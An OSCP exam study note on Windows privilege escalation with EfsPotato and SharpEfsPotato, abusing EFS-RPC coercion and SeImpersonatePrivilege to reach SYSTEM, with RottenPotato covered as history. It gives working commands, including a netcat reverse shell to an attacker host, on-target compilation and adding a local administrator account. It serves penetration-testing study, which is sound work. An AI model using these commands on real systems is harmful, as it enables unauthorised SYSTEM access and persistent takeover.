---
tags: [oscp, privesc, windows, potato, efspotato, rottenpotato]
aliases: [RottenPotato, EfsPotato, SharpEfsPotato, EfsRpc]
---

# :LiBomb: RottenPotato (legacy) & EfsPotato

Back to [[00 - Which Potato to Use]]

Two things in one note: the **historical** RottenPotato (context only) and the very useful **EfsPotato / SharpEfsPotato** (EFS-RPC coercion) which often works when other potatoes are patched.

---

## :LiHistory: RottenPotato / RottenPotatoNG (legacy — context only)
The original local-token impersonation attack. **Superseded** by JuicyPotato (more CLSIDs/ports) and then PrintSpoofer/RoguePotato. You generally won't use it on the exam, but every later potato descends from it.
- Needs a Meterpreter-style context historically; brittle.
- If you read "RottenPotato" in older writeups, reach for [[JuicyPotato]] or [[PrintSpoofer]] instead.

References: `https://github.com/breenmachine/RottenPotatoNG`

---

## :LiFlame: EfsPotato / SharpEfsPotato (use this one)

> [!success] Great modern fallback
> Abuses **MS-EFSR (the Encrypting File System Remote protocol, EfsRpc)** to coerce SYSTEM authentication. Works across **Windows 8 → 11 / Server 2012 → 2022**, often when PrintSpoofer's Spooler is off and JuicyPotato is patched.

### When to use
- `SeImpersonatePrivilege` Enabled.
- Spooler disabled (PrintSpoofer out) **and** box too new for JuicyPotato.
- You want a reliable alternative to [[GodPotato]].

### :LiDownload: What to download
- `EfsPotato.exe` (zcgonvh) — sometimes compiled from a single `.cs` with `csc.exe` on target.
- `SharpEfsPotato.exe` (bugch3ck) — prebuilt C# variant.

### :LiListOrdered: Step-by-step (SharpEfsPotato)
```cmd
:: test
SharpEfsPotato.exe -p C:\Windows\System32\cmd.exe -a "/c whoami > C:\Windows\Temp\o.txt"

type C:\Windows\Temp\o.txt

:: reverse shell
SharpEfsPotato.exe -p C:\Windows\Temp\nc.exe -a "<KALI> 443 -e cmd.exe"
```

### :LiListOrdered: Step-by-step (EfsPotato, compile-on-target)
If only the `.cs` is available and `csc.exe` exists on target:
```cmd
:: find csc.exe
dir /s /b %WINDIR%\Microsoft.NET\Framework\csc.exe

:: compile
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe EfsPotato.cs

:: run
EfsPotato.exe "whoami"

EfsPotato.exe "net localgroup administrators user /add"
```

### :LiTriangleAlert: Common errors & fixes

> [!bug] `The pipe is being closed` / RPC errors on a pipe
> EfsPotato tries multiple EFSR pipes (`\pipe\lsarpc`, `\pipe\efsrpc`, `\pipe\samr`...). Newer versions let you pick the pipe with an extra arg — try a different pipe if the default fails.

> [!bug] `csc.exe not found`
> No .NET compiler on target. Use the **precompiled** `SharpEfsPotato.exe` instead, or compile on Kali with mono/`csc`.

> [!bug] Access denied / privilege not held
> Confirm `whoami /priv` shows SeImpersonate **Enabled**. Re-spawn the shell if needed.

> [!bug] No shell back
> Standard reverse-shell checklist (IP/port/listener/firewall). Fall back to add-admin.

### :LiRefreshCw: Fallbacks
[[GodPotato]] (very similar coverage) → [[PrintSpoofer]] (if Spooler up) → [[RoguePotato]].

### :LiLibrary: References
- EfsPotato (zcgonvh): `https://github.com/zcgonvh/EfsPotato`
- SharpEfsPotato (bugch3ck): `https://github.com/bugch3ck/SharpEfsPotato`
- RottenPotatoNG (historical): `https://github.com/breenmachine/RottenPotatoNG`
